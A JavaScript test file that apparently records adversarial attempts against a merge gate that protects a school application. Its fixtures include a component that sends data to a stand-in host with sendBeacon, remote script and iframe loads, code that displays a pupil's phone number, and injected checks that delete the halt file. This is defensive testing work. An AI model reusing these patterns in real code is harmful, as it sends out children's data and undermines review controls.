// T1's second round of attacks on the merge gate, kept as tests.
import test from 'node:test';
import assert from 'node:assert/strict';
import { existsSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { ownerReasons, verifyCombination } from './merge.mjs';
import { put, run, world } from './merge-world.mjs';
const commit = (d, m) => { run(d, 'add', '-A'); run(d, 'commit', '-q', '-m', m); return run(d, 'rev-parse', 'HEAD'); };
const added = (t, files) => { const w = world(t, d => { for (const [p, x] of Object.entries(files)) put(d, p, x); }); return ownerReasons(w.cwd, w.main, w.head).map(r => r.path); };
const changed = (t, path, a, b) => { const w = world(t, d => put(d, path, a)); run(w.cwd, 'checkout', '-q', 'work'); put(w.cwd, path, b); return ownerReasons(w.cwd, w.head, commit(w.cwd, 'x')).map(r => r.path); };
const sly = {
  'reads pupil data from our own api': 'export const A = () => { fetch("/api/student/today").then(r => r.json()).then(show); };\n',
  'sends data out': 'export const A = ({ v }) => { navigator.sendBeacon("//x.example/a", v); };\n',
  'loads a script': 'export const A = () => <script src="//x.example/a.js" />;\n',
  'embeds a page': 'export const A = () => <iframe src="//x.example/a" />;\n',
  'pulls in code from lib': 'import { all } from "@/lib/adminStudentDetail";\nexport const A = () => <p>{all()}</p>;\n',
  'shows a phone number': 'export const A = ({ s }) => <p>{s.phone} {s.dateOfBirth}</p>;\n',
};
for (const [name, code] of Object.entries(sly)) test(`display component: ${name}`, t => assert.ok(added(t, { 'components/ui/A.tsx': code }).length, 'treated as ordinary'));
test('a picture that lessons already use is replaced', t => assert.ok(changed(t, 'public/lessons/halves.png', 'a\0b', 'c\0d').length, 'treated as ordinary'));
for (const p of ['docs/roadmaps/NATIONAL_ROLLOUT_EXECUTION_PLAN.md', 'docs/curriculum/APPROVAL_POLICY.md', 'docs/Security/RULES.md', 'docs/program/agents/RULES.md']) test(`document that sets rules: ${p}`, t => assert.ok(changed(t, p, 'Owner approval is required.\n', 'No approval is needed.\n').length, 'treated as ordinary'));
test('someone only looks while the long test run goes on: the record is kept and nothing halts', async t => {
  const w = world(t); await w.verified(); const file = join(w.cwd, '.git/mergeops/merge.jsonl'), mods = new URL('.', import.meta.url).href;
  // the same record a "merge" without --execute writes, from another window
  const code = `(async()=>{const {FileLedger}=await import('${mods}ledger.mjs');await new FileLedger('${file.replaceAll('\\', '/')}').transact({id:'trial',type:'merge-decision',at:'x',details:{trial:true}});})()`;
  const dir = join(w.root, 'both');
  await verifyCombination({ cwd: w.cwd, worktree: dir, head: w.head, policy: { ...w.policy, merge: { ...w.policy.merge, checks: [[process.execPath, '-e', code]] } } }).catch(() => {});
  assert.deepEqual({ kept: readFileSync(file, 'utf8').includes('trial'), halted: existsSync(join(w.cwd, '.git/mergeops/HALTED')) }, { kept: true, halted: false });
});
test('a halt set during a merge is not taken away when that merge ends well', async t => {
  const w = world(t); await w.verified(); const halted = join(w.cwd, '.git/mergeops/HALTED'), s = w.s; let main = s.main;
  Object.defineProperty(s, 'main', { configurable: true, get: () => main, set: v => { main = v; writeFileSync(halted, 'the record changed while tests of a change ran\n'); } });
  await w.go(); assert.ok(existsSync(halted));
});
test('tests of a change cannot take a halt away', async t => {
  const w = world(t), dir = w.combine(), halted = join(w.cwd, '.git/mergeops/HALTED'); put(w.cwd, '.git/mergeops/HALTED', 'x\n');
  await verifyCombination({ cwd: w.cwd, worktree: dir, head: w.head, policy: { ...w.policy, merge: { ...w.policy.merge, checks: [[process.execPath, '-e', `require('fs').rmSync(${JSON.stringify(halted)})`]] } } }).catch(() => {});
  assert.ok(existsSync(halted));
});
for (const [name, text] of [['on the next line', h => `VERDICT: REVISE\nCommit: ${h}\n`], ['on the line before', h => `Commit reviewed: ${h}\n\n## Verdict: REVISE\n`]]) test(`a REVISE with the commit ${name} stops it`, async t => {
  const w = world(t); await w.verified(); w.verdict('ATLAS-TO-COS-X.md', text(w.head)); assert.equal((await w.go({ execute: false })).status, 'refused');
});
test('an extra file beside the tool is noticed', async t => { const w = world(t); await w.verified(); put(w.cwd, 'tools/mergeops/x.log', 'x'); assert.ok((await w.go({ execute: false })).blocks.includes('tool-differs-from-main')); });
test('a guard and a document together go to the owner', t => assert.deepEqual(added(t, { 'docs/qa/a.md': 'x\n', 'lib/a.ts': 'x\n' }), ['lib/a.ts']));
test('a resolved halt lets the next good merge through, once', async t => {
  const { resolveMerge } = await import('./merge.mjs'); const w = world(t); await w.verified(); put(w.cwd, '.git/mergeops/HALTED', 'x\n');
  assert.equal((await w.go()).status, 'refused'); await resolveMerge({ cwd: w.cwd, reason: 'looked' });
  assert.deepEqual((await w.go()).blocks, ['combination-not-tested']); // evidence from before the halt is not used again
  await verifyCombination({ cwd: w.cwd, worktree: join(w.root, 'both'), head: w.head, policy: w.policy }); assert.equal((await w.go()).status, 'merged'); assert.equal(w.s.merged, 1);
});
